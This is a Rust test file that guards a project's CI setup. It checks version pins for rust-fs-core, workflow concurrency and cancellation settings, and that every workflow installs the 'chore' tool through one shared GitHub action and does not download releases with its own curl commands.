        let line = "run: git clone --depth 1 --branch v0.2.10 \
                    https://github.com/antimatter-studios/rust-fs-core.git ../rust-fs-core\n";
        assert_eq!(
            am_fs_core_versions_declared(line),
            vec![(
                "the `git clone --branch` ref".to_string(),
                "0.2.10".to_string()
            )],
        );
    }

    /// `chores.yml` explains its pin in prose naming versions. Reading
    /// those would report a disagreement with nothing to edit.
    #[test]
    fn a_comment_naming_a_version_is_not_a_declaration() {
        let yaml = "  # FS_CORE_REF: v0.2.11 is the first release that packages it\n  \
                    # rust-fs-core = { version = \"0.2.10\" }\n";
        assert!(am_fs_core_versions_declared(yaml).is_empty());
    }

    /// `release.yml` clones `--branch "$(pin FS_CORE_REF)"`. That reads
    /// `chores.yml`, not a second pin, and counting it would make the
    /// guard unsatisfiable.
    #[test]
    fn a_branch_that_is_a_variable_is_not_a_declaration() {
        let line = "git clone --depth 1 --branch \"$(pin FS_CORE_REF)\" \
                    \"$(pin FS_CORE_URL)\" ../rust-fs-core\n";
        assert!(am_fs_core_versions_declared(line).is_empty());
    }

    /// A branch name is not a version. A pin moved to `main` is a pin
    /// abandoned, and the empty result makes its file miscounted, which
    /// the guard fails on separately.
    #[test]
    fn a_branch_name_is_not_a_version() {
        assert_eq!(as_version("main"), None);
        assert_eq!(as_version("v0.2"), None);
        assert_eq!(as_version("v0.2.13"), Some("0.2.13".to_string()));
    }
}

/// Every commit on `main` gets a whole CI run. With `cancel-in-progress: true`
/// for every event, a merge cancelled the run of the merge before it, and
/// `ci-ok` failed on jobs that were cancelled rather than broken: a red mark on
/// a commit nobody had finished testing. And GitHub keeps one pending run per
/// concurrency group, so a third merge cancels a second one still queued even
/// with cancelling switched off. So a push is a group of its own, keyed by its
/// commit, and only a pull request's superseded run is cancelled.
#[test]
fn ci_cancels_only_a_pull_requests_superseded_run() {
    let path = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join(".github/workflows/ci.yml");
    let text = std::fs::read_to_string(&path).expect("read ci.yml");
    let (mut group, mut cancel) = (None, None);
    let mut inside = false;
    for line in text.lines() {
        if line.starts_with("concurrency:") {
            inside = true;
            continue;
        }
        if inside {
            if !line.starts_with(' ') && !line.trim().is_empty() {
                break;
            }
            if let Some(v) = line.trim().strip_prefix("group:") {
                group = Some(v.trim().to_string());
            }
            if let Some(v) = line.trim().strip_prefix("cancel-in-progress:") {
                cancel = Some(v.trim().to_string());
            }
        }
    }
    assert_eq!(
        cancel.as_deref(),
        Some("${{ github.event_name == 'pull_request' && !startsWith(github.event.pull_request.title, 'red:') }}"),
        "ci.yml cancels a run that is not a pull request's"
    );
    let group = group.expect("ci.yml declares a concurrency group");
    assert!(
        group.contains("github.event.pull_request.number || github.sha"),
        "ci.yml's concurrency group is shared between pushes, so a queued push run is \
         cancelled by the next: {group}"
    );
}

/// Every `curl` command in a shell script or workflow, comments dropped and
/// `\` continuations joined, so a flag on the next line still counts.
fn curl_commands(text: &str) -> Vec<String> {
    let mut commands = Vec::new();
    let mut joined = String::new();
    for line in text.lines() {
        let line = line.trim();
        if line.starts_with('#') {
            continue;
        }
        let continued = line.ends_with('\\');
        joined.push_str(line.trim_end_matches('\\'));
        joined.push(' ');
        if continued {
            continue;
        }
        if joined
            .split(|c: char| c.is_whitespace() || c == '(' || c == '|')
            .any(|word| word == "curl")
        {
            commands.push(joined.trim().to_string());
        }
        joined.clear();
    }
    commands
}

/// Every workflow and composite action installs chore through core's one
/// action.
///
/// The installer used to be a copy of a script in every repository, in four
/// variants, each pinning a version of its own: this one spelled the
/// release's file names, the `uname` mapping and the checksum by hand, and
/// this repository also carried a `CHORE_VERSION` in six workflows. The
/// naming belongs to whoever publishes the release, so it is one action now
/// (rust-fs-core#156), and it resolves the newest release with
/// `releases/latest`, keeping the checksum check.
///
/// So nothing may run a local installer again, and nothing may install
/// chore from another ref: `latest` is the moving tag, and chores.yml's
/// `chore_min_version` is the floor the installed version must clear.
#[test]
fn every_workflow_that_installs_chore_uses_cores_action() {
    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR"));
    let mut sources = Vec::new();
    for entry in std::fs::read_dir(root.join(".github/workflows")).expect("read .github/workflows")
    {
        sources.push(entry.expect("a workflow").path());
    }
    for entry in std::fs::read_dir(root.join(".github/actions")).expect("read .github/actions") {
        sources.push(entry.expect("an action").path().join("action.yml"));
    }
    let mut installers = 0;
    let mut local = Vec::new();
    let mut mismatched = Vec::new();
    for path in &sources {
        let text = std::fs::read_to_string(path).expect("read a workflow or action");
        for line in text.lines() {
            let line = line.trim_start();
            if line.starts_with('#') {
                continue;
            }
            if line.contains("scripts/ci-install-chore.sh") {
                local.push(format!("{}: {line}", path.display()));
            }
            if line.starts_with("uses: ") && line.contains("/install-chore@") {
                installers += 1;
                // `latest` for a job that only reads, and a 40-hex commit for a
                // job holding a write token, which may not run a movable ref
                // (tests/scripts/test-write-jobs-pinned.sh). The pin says which
                // tag it stands for, as every other pinned action here does.
                let follows_latest = line.ends_with("/install-chore@latest");
                let pinned_to_latest = line.ends_with("# latest")
                    && line.split("/install-chore@").nth(1).is_some_and(|rest| {
                        rest.split_whitespace().next().is_some_and(|sha| {
                            sha.len() == 40 && sha.chars().all(|c| c.is_ascii_hexdigit())
                        })
                    });
                if !follows_latest && !pinned_to_latest {
                    mismatched.push(format!("{}: {line}", path.display()));
                }
            }
        }
    }
    assert!(
        installers >= 12,
        "expected every job that installs chore to use the action; found {installers} steps that do"
    );
    assert!(
        local.is_empty(),
        "these workflows run a local installer; the one copy is rust-fs-core's action: {local:?}"
    );
    assert!(
        mismatched.is_empty(),
        "these steps install chore from something other than the action's `latest` tag: {mismatched:?}"
    );
}

/// No workflow downloads a chore release itself.
///
/// GitHub's release download answers an occasional HTTP 500, and a `curl`
/// with no retry turns that one answer into a red job before anything under
/// test has run. The download that retried for it was
/// `scripts/ci-install-chore.sh` (#256); that script is rust-fs-core's
/// action now, where the retry and the checksum check live, and the action
/// is the one copy that knows the release's file names. A workflow or a
/// composite action here that grew its own copy would be a second naming of
/// them.
#[test]
fn no_workflow_downloads_a_chore_release_itself() {
    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR"));
    let mut sources: Vec<std::path::PathBuf> = Vec::new();
    for entry in std::fs::read_dir(root.join(".github/workflows")).expect("read .github/workflows")
    {
        sources.push(entry.expect("a workflow").path());
    }
    let actions = root.join(".github/actions");
    for entry in std::fs::read_dir(&actions).expect("read .github/actions") {
        sources.push(entry.expect("an action").path().join("action.yml"));
    }
    let mut local = Vec::new();
    for path in &sources {
        let text = std::fs::read_to_string(path).expect("read a workflow or action");
        for command in curl_commands(&text) {
            if command.contains("chore/releases/download") {
                local.push(format!("{}: {command}", path.display()));
            }
        }
    }
    assert!(
        local.is_empty(),
        "these workflows download a chore release themselves; the one copy is \
         antimatter-studios/rust-fs-core/.github/actions/install-chore@latest: {local:#?}"
    );
}
#[test]
fn optimized_test_profile_disables_lto() {
    let manifest = include_str!("../Cargo.toml");
    let profile = manifest
        .split("[profile.test-opt]")
        .nth(1)
        .expect("test-opt profile missing")
        .split('[')
        .next()
        .unwrap();
    let settings: Vec<_> = profile.lines().map(str::trim).collect();
    assert!(settings.contains(&"inherits = \"release\""));
    assert!(settings.contains(&"lto = false"));
    assert!(settings.contains(&"codegen-units = 16"));
}
